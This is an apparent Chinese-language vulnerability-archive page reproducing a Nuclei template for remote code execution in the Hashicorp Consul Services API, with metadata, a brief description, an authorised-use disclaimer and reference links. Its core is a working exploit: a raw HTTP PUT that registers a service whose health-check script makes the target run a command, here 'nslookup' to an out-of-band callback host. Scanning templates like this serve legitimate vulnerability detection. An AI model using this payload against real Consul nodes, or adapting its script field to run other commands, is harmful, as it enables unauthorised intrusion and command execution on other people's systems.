---
title: 'hashicorp-consul-rce: Hashicorp Consul Services API - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: hashicorp
product: Hashicorp Consul
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hashicorp-consul-rce.yaml
biupoc_url: https://poc.biu.life/ti/DZpCsXnUj1dPSF3grqYAahPAw-zFuuPax5sdjAdK3DqhaEXnPrbWXn9ix1yMjk5CuewSBezJEbFM5D4wlb8kCvj8X9q6bfaAVAM3oQnagcid-FjjkJ8NHA
references:
- https://github.com/owalid/consul-rce
- https://www.rapid7.com/db/modules/exploit/multi/misc/consul_service_exec/
- https://www.exploit-db.com/exploits/51117
- https://blog.pentesteracademy.com/hashicorp-consul-remote-command-execution-via-services-api-d709f8ac3960
- https://www.hashicorp.com/en/blog/protecting-consul-from-rce-risk-in-specific-configurations
- https://www.exploit-db.com/exploits/46074
- https://github.com/sha-16/HashiCorp-Consul-RCE
- https://security.snyk.io/vuln/SNYK-GOLANG-GITHUBCOMHASHICORPCONSULAGENT-559114
- https://www.rapid7.com/db/vulnerabilities/hashicorp-consul-command-exec-via-services/
- https://www.cnblogs.com/Hi-blog/p/Hashicorp_Consul_Service_API_RCE.html
- https://github.com/blackm4c/CVE-2021-41805
---

# hashicorp-consul-rce: Hashicorp Consul Services API - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DZpCsXnUj1dPSF3grqYAahPAw-zFuuPax5sdjAdK3DqhaEXnPrbWXn9ix1yMjk5CuewSBezJEbFM5D4wlb8kCvj8X9q6bfaAVAM3oQnagcid-FjjkJ8NHA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hashicorp Consul
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hashicorp Consul Services API is vulnerable to an attack that can be leveraged to perform remote command execution on Consul nodes.

## PoC

```yaml
id: hashicorp-consul-rce

info:
  name: Hashicorp Consul Services API - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: Hashicorp Consul Services API is vulnerable to an attack that can be leveraged to perform remote command execution on Consul nodes.
  reference:
    - https://www.exploit-db.com/exploits/46074
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-78
  metadata:
    max-request: 1
  tags: hashicorp,rce,oast,intrusive,edb,vuln

http:
  - raw:
      - | # Create USER
        PUT /v1/agent/service/register HTTP/1.1
        Host: {{Hostname}}

        {
          "ID": "{{randstr}}",
          "Name": "{{randstr}}",
          "Address": "127.0.0.1",
          "Port": 80,
          "check": {
            "script": "nslookup {{interactsh-url}}",
            "interval": "10s",
            "Timeout": "86400s"
          }
        }

    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"
# digest: 4b0a00483046022100e358945d15894b2cda8036f6aa1d139a49c8119aa004fd91b6f3810034a6c50e022100e3440a363c5786be3b37a3ff0f65af21a71b1151aa5e41644dd69e89ea7d39bf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hashicorp-consul-rce-hashicorp-consul-services-api-remote-code-execution.yaml`](../../pocs/2025/2025_hashicorp-consul-rce-hashicorp-consul-services-api-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hashicorp-consul-rce.yaml
- https://github.com/owalid/consul-rce
- https://www.rapid7.com/db/modules/exploit/multi/misc/consul_service_exec/
- https://www.exploit-db.com/exploits/51117
- https://blog.pentesteracademy.com/hashicorp-consul-remote-command-execution-via-services-api-d709f8ac3960
- https://www.hashicorp.com/en/blog/protecting-consul-from-rce-risk-in-specific-configurations
- https://www.exploit-db.com/exploits/46074
- https://github.com/sha-16/HashiCorp-Consul-RCE
- https://security.snyk.io/vuln/SNYK-GOLANG-GITHUBCOMHASHICORPCONSULAGENT-559114
- https://www.rapid7.com/db/vulnerabilities/hashicorp-consul-command-exec-via-services/
- https://www.cnblogs.com/Hi-blog/p/Hashicorp_Consul_Service_API_RCE.html
- https://github.com/blackm4c/CVE-2021-41805
